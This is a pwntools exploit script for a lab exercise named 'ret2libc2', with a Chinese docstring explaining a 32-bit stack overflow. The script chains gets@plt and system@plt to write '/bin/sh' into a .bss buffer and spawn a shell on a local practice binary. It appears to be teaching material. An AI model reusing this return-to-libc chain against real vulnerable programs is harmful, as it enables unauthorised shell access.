#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2libc2
靶机: ret2libc2 (i386, NX enabled, No PIE, No Canary, Partial RELRO)

与 ret2libc1 的差别: 二进制里已经没有 "/bin/sh" 了(所有段都搜不到), 但有 gets。
思路是"借 gets 造参数":
    第一次调用 gets 把 "/bin/sh" 写进缓冲区, 再让控制流回到 system 并以该缓冲区为参数。

栈布局(main ret 之后):
    偏移 112: gets@plt        <- main 的返回地址, 进入 gets
    偏移 116: system@plt      <- gets 的返回地址, gets 返回后直接进入 system
    偏移 120: buf2            <- gets 的参数: 把输入写到 buf2
    偏移 124: buf2            <- system 的参数: [esp+4]

为什么 buf2 要写两次?
    gets 返回时执行 ret, 会把偏移 116 的 system 弹入 eip, esp 随之指向偏移 120。
    此时偏移 120 的 buf2 变成了 system 的"返回地址"占位, system 真正读的参数在 [esp+4],
    也就是偏移 124 —— 所以偏移 124 还要再放一次 buf2。
"""
from pwn import *

context(arch='i386', os='linux', log_level='debug')

gets_plt   = 0x08048460      # gets@plt
system_plt = 0x08048490      # system@plt
buf2       = 0x0804a080      # .bss 中的全局数组 buf2, 可写可读(无需可执行)

payload  = b'A' * 112        # 0x6c + 4
payload += p32(gets_plt)     # main 的返回地址 -> gets
payload += p32(system_plt)   # gets 的返回地址 -> system
payload += p32(buf2)         # gets 的参数: 读入到 buf2
payload += p32(buf2)         # system 的参数: [esp+4] = buf2

assert b'\n' not in payload

print("[*] payload len =", len(payload))
hexdump(payload)

p = process('./ret2libc2')
p.sendline(payload)
p.sendline(b'/bin/sh')       # 这一行由 gets 读入 buf2
p.interactive()
